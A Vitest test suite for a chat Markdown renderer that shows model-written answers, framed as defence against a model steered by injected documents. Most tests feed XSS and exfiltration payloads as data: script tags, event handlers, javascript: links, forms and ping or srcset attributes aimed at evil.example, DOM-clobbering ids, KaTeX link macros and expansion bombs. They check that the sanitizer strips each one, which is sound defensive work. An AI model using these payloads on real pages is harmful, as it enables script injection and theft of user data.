import { describe, expect, it } from 'vitest';
import { renderToStaticMarkup } from 'react-dom/server';
import ChatMarkdown from '../ChatMarkdown';
import { WithWords } from './withWords';

// The Markdown of the chat is what a model wrote, and the model writes what the documents it read told it to:
// nothing in it runs, loads or reaches the page's own markers. The shapes below are the ones an attacker writes.

const nothing = () => false;
const everything = () => true;

const draw = (markdown: string, options: { allow?: (src: string) => boolean; zoomable?: boolean; normalize?: boolean } = {}) =>
    renderToStaticMarkup(
        <WithWords>
            <ChatMarkdown content={markdown} allowImageSrc={options.allow ?? nothing} zoomableMedia={options.zoomable} normalizeMathDelimiters={options.normalize} />
        </WithWords>,
    );

/** The attribute names of every element in the markup: what a page may have been made to do by one. */
const attributesOf = (html: string): string[] => [...html.matchAll(/<[a-zA-Z][^>]*?\s([a-zA-Z:-]+)=/g)].map((match) => match[1]);

describe('what is drawn', () => {
    it('is a document in a `chat-md` root, with no class of the kit\'s or of the old Markdown', () => {
        const html = draw('# Title\n\nA paragraph with `code`, **strong** and a [link](https://example.org/).');
        expect(html.startsWith('<div class="chat-md">')).toBe(true);
        expect(html).toContain('<h1>Title</h1>');
        expect(html).not.toMatch(/growi|markdown-content|\bui-/);
    });

    it('draws GFM: a table, a task list, a footnote, a strikethrough', () => {
        const html = draw('| a | b |\n| - | - |\n| 1 | 2 |\n\n- [x] done\n- [ ] todo\n\nText[^1] ~~old~~\n\n[^1]: the note');
        expect(html).toContain('<table>');
        expect(html).toContain('type="checkbox"');
        expect(html).toContain('chat-md-task-list');
        expect(html).toContain('chat-md-footnotes');
        expect(html).toContain('<del>old</del>');
    });

    it('draws an inline formula and a display one, and the LaTeX delimiters when told to', () => {
        const html = draw('so $a^2$ and\n\n$$\n\\frac{1}{2}\n$$');
        expect(html).toContain('class="katex"');
        expect(html).toContain('katex-display');
        expect(draw('\\(x\\)', { normalize: true })).toContain('class="katex"');
        expect(draw('\\(x\\)')).not.toContain('class="katex"');
    });

    it('draws the callouts, the `:::` directive with its label, and a [[wiki]] link', () => {
        const callout = draw('> [!WARNING]\n> careful');
        expect(callout).toContain('chat-md-alert chat-md-alert--warning');
        // The heading (its icon and the word of the kind) is made from the class the plugin put on.
        expect(callout).toMatch(/<div class="chat-md-alert-heading"><svg[^>]*aria-hidden="true"[^>]*>.*<\/svg>Warning<\/div>/);
        const directive = draw(':::tip[Custom]\nbody\n:::');
        expect(directive).toContain('chat-md-alert--tip');
        expect(directive).toMatch(/<div class="chat-md-alert-heading"><svg[^>]*>.*<\/svg>Custom<\/div>/);
        expect(draw('[[label>./Math]]')).toContain('<a href="./Math">label</a>');
    });

    it('draws a fence in a box with its language, a file name, a copy button; a one-liner without the bar', () => {
        const html = draw('```ts:src/count.ts\nconst a = 1;\nconst b = 2;\n```\n\n```\none line\n```');
        expect(html).toContain('chat-md-code-filename">src/count.ts');
        expect(html).toContain('chat-md-code-block--single-line');
        expect(html.match(/chat-md-code-copy/g)).toHaveLength(2);
        expect(html).toContain('aria-label="Copy code"');
        expect(html).toContain('title="Copy code"');
    });

    it('draws a csv fence as a table and a csv-h fence with a header', () => {
        const html = draw('```csv\na,b\n1,"x,y"\n```\n\n```csv-h\nname,age\nann,3\n```');
        expect(html).toContain('<td>x,y</td>');
        expect(html).toContain('<th>name</th>');
    });

    it('draws a ```math fence as a display formula (rehype-katex takes it) and a ```katex fence in its block', () => {
        expect(draw('```math\nE=mc^2\n```')).toContain('katex-display');
        expect(draw('```katex\nE=mc^2\n```')).toContain('chat-md-katex-block');
    });
});

describe('the names a document is drawn with', () => {
    it('are the chat\'s own: a Bootstrap name is `chat-md-bs-…`, so a page\'s `.btn` and `.alert` do not reach it', () => {
        const html = draw('<span class="badge bg-primary">x</span> <button class="btn btn-primary">go</button>\n\n<div class="alert alert-warning m-0">w</div>\n\n<table class="table table-striped"><tr><td>1</td></tr></table>');
        expect(html).toContain('class="chat-md-bs-badge chat-md-bs-bg-primary"');
        expect(html).toContain('class="chat-md-bs-btn chat-md-bs-btn-primary"');
        expect(html).toContain('class="chat-md-bs-alert chat-md-bs-alert-warning chat-md-bs-m-0"');
        expect(html).toContain('class="chat-md-bs-table chat-md-bs-table-striped"');
        for (const [, names] of html.matchAll(/class="([^"]*)"/g)) {
            for (const name of names.split(/\s+/)) {
                // KaTeX's names are its sheet's (in a layer of its own); a fence's language is read, not styled.
                if (/^(katex|language-)/.test(name)) continue;
                expect(name, names).toMatch(/^chat-md(-|$)/);
            }
        }
    });

    it('keeps the document\'s `alert` apart from the callout `> [!NOTE]` makes', () => {
        const html = draw('<div class="alert">a</div>\n\n> [!NOTE]\n> n');
        expect(html).toContain('class="chat-md-bs-alert"');
        expect(html).toContain('class="chat-md-alert chat-md-alert--note"');
    });

    it('drops a class that is not on the list: a host\'s global class, and the chat\'s own blocks\'', () => {
        const html = draw('<div class="modal-backdrop position-fixed chat-md-code-block chat-md-code-copy hljs mx-3 sr-only">x</div>');
        expect(html).not.toMatch(/modal-backdrop|position-fixed|hljs|mx-3|sr-only/);
        expect(html).not.toContain('chat-md-code-block');
        expect(html).not.toContain('chat-md-code-copy');
    });
});

describe('what a model may not make the page do', () => {
    it('runs no script: <script>, on* handlers, javascript: links, <style>, <iframe>, <object>, <embed>, a form, an SVG', () => {
        const html = draw([
            '<script>alert(1)</script>',
            '<img src=x onerror="alert(2)">',
            '<a href="javascript:alert(3)">js</a>',
            '<a href="JaVaScRiPt:alert(4)">js2</a>',
            '<a href="&#106;avascript:alert(5)">js3</a>',
            '<a href="data:text/html;base64,PHNjcmlwdD4=">data</a>',
            '<style>*{display:none}</style>',
            '<iframe src="https://evil.example/"></iframe>',
            '<object data="x"></object><embed src="x">',
            '<form action="https://evil.example/"><input name="p"><button>Pay</button></form>',
            '<svg onload="alert(6)"><script>alert(7)</script></svg>',
            '<math><mi xlink:href="javascript:alert(8)">x</mi></math>',
            '<div onclick="alert(9)" style="position:fixed;inset:0">cover</div>',
            '[md](javascript:alert(10))',
            '![x](javascript:alert(11))',
        ].join('\n\n'), { allow: everything });
        expect(html).not.toMatch(/<script|<style|<iframe|<object|<embed|<form|<svg|<math|<input name|onerror|onclick|onload|javascript:|data:text|style=/i);
        expect(html).not.toMatch(/href="[^"]*(?:javascript|data):/i);
    });

    it('has no attribute but the schema\'s: no `style`, no `on*`, no `srcset`, no `formaction`, no `data-chat-…` marker, no `ping`', () => {
        const html = draw([
            '<div data-chat-modal="999999" data-chat-inert="1" data-chat-keys data-ai-chat-layer data-chat-theme="light" data-row-key="x">spoof</div>',
            '<a href="https://example.org/" ping="https://evil.example/log" onfocus="x()">a</a>',
            '<img src="/a.png" srcset="https://evil.example/a.png 2x" alt="a">',
            '<button formaction="https://evil.example/" onclick="x()">b</button>',
            '<div role="dialog" aria-modal="true" tabindex="0">d</div>',
        ].join('\n\n'), { allow: everything });
        const names = attributesOf(html);
        for (const forbidden of ['style', 'accesskey', 'srcset', 'formaction', 'ping', 'onclick', 'onfocus', 'tabindex', 'aria-modal', 'data-chat-modal', 'data-chat-inert', 'data-chat-keys', 'data-ai-chat-layer', 'data-chat-theme', 'data-row-key']) {
            expect(names, forbidden).not.toContain(forbidden);
        }
        expect(html).not.toContain('role="dialog"');
    });

    it('does not let an id or a name clobber the page: both are prefixed (`user-content-`), so `document.body` and `getElementById` stay what they are', () => {
        const html = draw('<a id="__proto__" name="documentElement" href="#x">a</a>\n\n<form id="body"></form><img name="getElementById" id="cookie" src="/x.png" alt="">', { allow: everything });
        for (const [, name] of html.matchAll(/\s(?:name|id)="([^"]*)"/g)) expect(name).toMatch(/^user-content-/);
        expect(html).toContain('name="user-content-documentElement"');
        expect(html).not.toContain('<form');
    });

    it('turns a `javascript:` and a `data:` image into no image at all', () => {
        const html = draw('![a](javascript:alert(1)) ![b](data:image/svg+xml;base64,PHN2Zy8+) ![c](vbscript:x)', { allow: everything });
        expect(html).not.toMatch(/javascript:|data:image|vbscript:/);
    });

    it('draws a link as a link: no `target`/`rel` combination that hands over the opener', () => {
        const html = draw('<a href="https://example.org/" target="_blank" rel="opener">x</a>');
        expect(html).not.toContain('rel="opener"');
    });

    it('keeps KaTeX from drawing a link or a picture: \\href, \\url, \\includegraphics, \\htmlClass', () => {
        const html = draw('$\\href{javascript:alert(1)}{x}$ $\\url{https://evil.example/}$ $\\includegraphics{https://evil.example/p.png}$ $\\htmlClass{modal-backdrop}{y}$ $\\htmlData{a=b}{z}$');
        // (The source stays in the formula's `annotation`, as text.) No link, no picture, no class or data attribute from the TeX.
        expect(html).not.toMatch(/<a[ >]|<img|\shref=|\ssrc=|class="[^"]*modal-backdrop|data-a=/);
        expect(html.match(/mathcolor="#cc0000"/g)).toHaveLength(5);
    });

    it('holds KaTeX to a size: a rule of 1e9em is drawn at the limit (50em) or less', () => {
        const html = draw('$$\\rule{1e9em}{1e9em}$$ and $\\rule{1000em}{1000em}$');
        const sizes = [...html.matchAll(/(?:width|height|border-\w+-width):\s*([\d.e+-]+)em/g)].map((match) => Number(match[1]));
        expect(sizes.length).toBeGreaterThan(0);
        expect(Math.max(...sizes)).toBeLessThanOrEqual(50);
    });

    it('does not send a diagram or a picture anywhere by itself under a policy that refuses it', () => {
        const html = draw('![t](https://evil.example/p?q=secret)\n\n<img src="//evil.example/p">', { allow: nothing, zoomable: true });
        expect(html).not.toContain('<img');
    });
});

describe('what a model may write at any size', () => {
    it('is drawn, or refused, in a time that is far from the minutes of a pattern that grows with the square of it', () => {
        // (The wiki-link pattern's own growth is held in remarkPlugins.test.tsx at a size where the square is minutes; the bound here is the
        // parser's, which is not the chat's to fix: a few thousand characters of any opener, drawn in seconds even on a loaded machine.)
        for (const hostile of ['[['.repeat(4000), '[[a'.repeat(4000), `[[${'a'.repeat(20000)}`, `[[${'a>'.repeat(10000)}`, '[a]('.repeat(5000), '!['.repeat(5000), '*a'.repeat(5000), '_'.repeat(5000), '`'.repeat(5000), '<'.repeat(5000), '<a '.repeat(3000)]) {
            const start = performance.now();
            draw(hostile);
            expect(performance.now() - start, hostile.slice(0, 12)).toBeLessThan(10_000);
        }
    }, 120_000);

    it('draws a table of a few thousand rows and a deep list and quote without throwing', () => {
        const rows = `| a | b |\n| - | - |\n${'| 1 | 2 |\n'.repeat(3000)}`;
        expect(draw(rows)).toContain('<table>');
        expect(() => draw('> '.repeat(500) + 'deep')).not.toThrow();
        expect(() => draw(Array.from({ length: 200 }, (_, depth) => `${'  '.repeat(depth)}- item`).join('\n'))).not.toThrow();
    }, 60_000);

    it('draws a csv fence of more cells than a table is made of as the code it is, and does not colour code past the limit', () => {
        const big = `a,b\n${'1,2\n'.repeat(15000)}`;
        const html = draw(`\`\`\`csv\n${big}\`\`\``);
        expect(html).not.toContain('<td>');
        expect(html).toContain('chat-md-code-block');
    }, 60_000);
});

describe('what a document may draw of a form', () => {
    it('draws every `<input>` as a disabled checkbox, as the sanitizer makes it (a text field is a form to type a password into), and no other field', () => {
        const tasks = draw('- [x] done\n- [ ] todo');
        expect(tasks.match(/<input[^>]*type="checkbox"[^>]*disabled/g)).toHaveLength(2);
        expect(tasks).toContain('checked');
        const html = draw('<input name="password" type="password">\n\n<input name="q">\n\n<input type="checkbox" name="agree">\n\n<textarea>t</textarea><select><option>o</option></select><button formaction="https://evil.example/">b</button>');
        const inputs = html.match(/<input[^>]*>/g) ?? [];
        expect(inputs).toHaveLength(3);
        for (const input of inputs) expect(input).toMatch(/type="checkbox"[^>]*disabled|disabled[^>]*type="checkbox"/);
        // A `<textarea>` opens text up to its end tag, so its line is drawn as the text it was written as (Issue #21): no field, no attribute.
        expect(html).not.toMatch(/<(?:textarea|select|option)|type="password"|<[^>]*\sformaction/);
    });
});

describe('links and buttons of a document', () => {
    it('a link to the web opens in a tab of its own that cannot reach back and sends no Referer; what the document wrote for `target` and `rel` is not read', () => {
        const html = draw('[a](https://example.org/a) <a href="http://example.org/b" target="_top" rel="opener">b</a> [c](//example.org/c)');
        const links = [...html.matchAll(/<a [^>]*>/g)].map((match) => match[0]);
        expect(links).toHaveLength(3);
        for (const link of links) {
            expect(link, link).toContain('target="_blank"');
            expect(link, link).toContain('rel="noopener noreferrer"');
        }
        expect(html).not.toMatch(/target="_top"|rel="opener"/);
    });

    it('a link to a place in the page or the app takes neither (the document\'s `target` is dropped), and a mail or phone link needs none', () => {
        const html = draw('[x](#x) [y](./y) [z](/z) [[wiki]] <a href="/q" target="_blank" rel="opener">q</a> <a href="mailto:a@example.org" target="_blank">m</a> <a href="tel:+81" target="_parent">t</a>');
        const links = [...html.matchAll(/<a [^>]*>/g)].map((match) => match[0]);
        expect(links.length).toBeGreaterThanOrEqual(7);
        for (const link of links) expect(link, link).not.toMatch(/target=|rel=/);
    });

    it('a picture refused is a link that opens in a tab of its own and sends no Referer', () => {
        const html = draw('![t](https://evil.example/p.png)');
        expect(html).toMatch(/<a [^>]*href="https:\/\/evil\.example\/p\.png"[^>]*>/);
        expect(html).toContain('rel="noopener noreferrer"');
        expect(html).toContain('target="_blank"');
    });

    it('a button is a button that does nothing: `type="button"` whatever it said or did not (a button with no type sends the form it is in)', () => {
        const html = draw('<button type="submit">a</button> <button type="reset">b</button> <button>c</button> <button type="button" formaction="https://evil.example/">d</button>');
        const buttons = [...html.matchAll(/<button[^>]*>/g)].map((match) => match[0]);
        expect(buttons).toHaveLength(4);
        for (const button of buttons) {
            expect(button, button).toContain('type="button"');
            expect(button, button).not.toMatch(/submit|reset|formaction/);
        }
    });

    it('inline code carries no attribute of the parser\'s (`node`)', () => {
        const html = draw('some `code` and\n\n```js\nconst a = 1;\n```');
        expect(html).not.toContain('node=');
        expect(html).not.toContain('[object Object]');
    });
});

describe('what KaTeX is held to', () => {
    it('a macro that expands into itself is stopped at the limit, and drawn as the error it is, in a time that is not the limit\'s', () => {
        const start = performance.now();
        const html = draw('$\\def\\a{\\b\\b}\\def\\b{\\c\\c}\\def\\c{\\d\\d}\\def\\d{\\e\\e}\\def\\e{\\f\\f}\\def\\f{\\g\\g}\\def\\g{\\h\\h}\\def\\h{\\i\\i}\\def\\i{\\j\\j}\\def\\j{x}\\a$');
        // 2^9 = 512 expansions of `x` and more of the macros: past 500 the formula is KaTeX's error (red), not 512 letters.
        expect(html).toContain('class="katex-error"');
        expect(html).toContain('Too many expansions');
        expect(html).not.toContain('class="katex"');
        expect(performance.now() - start).toBeLessThan(5000);
    });
});

describe('raw HTML that would swallow what follows (Issue #21)', () => {
    const message = 'Test <script> & "quote" \' % _ * ? 日本語とEnglish mix — Word.docx は何のファイルですか？';

    it('draws a person\'s message whole, its tags as text', () => {
        const html = renderToStaticMarkup(
            <WithWords>
                <ChatMarkdown content={message} allowImageSrc={nothing} rawHtml={false} />
            </WithWords>,
        );
        expect(html).toContain('&lt;script&gt;');
        expect(html).toContain('Word.docx は何のファイルですか？');
        expect(html).not.toContain('<script');
        expect(html).not.toContain('<b>');
    });

    it('keeps an answer\'s words after an unclosed <script>, <style> or <textarea>, and runs none of it', () => {
        for (const tag of ['script', 'style', 'textarea']) {
            const html = draw(`before <${tag}> after the tag\n\nnext paragraph`);
            expect(html).toContain('after the tag');
            expect(html).toContain('next paragraph');
            expect(html).not.toContain(`<${tag}`);
        }
    });
});
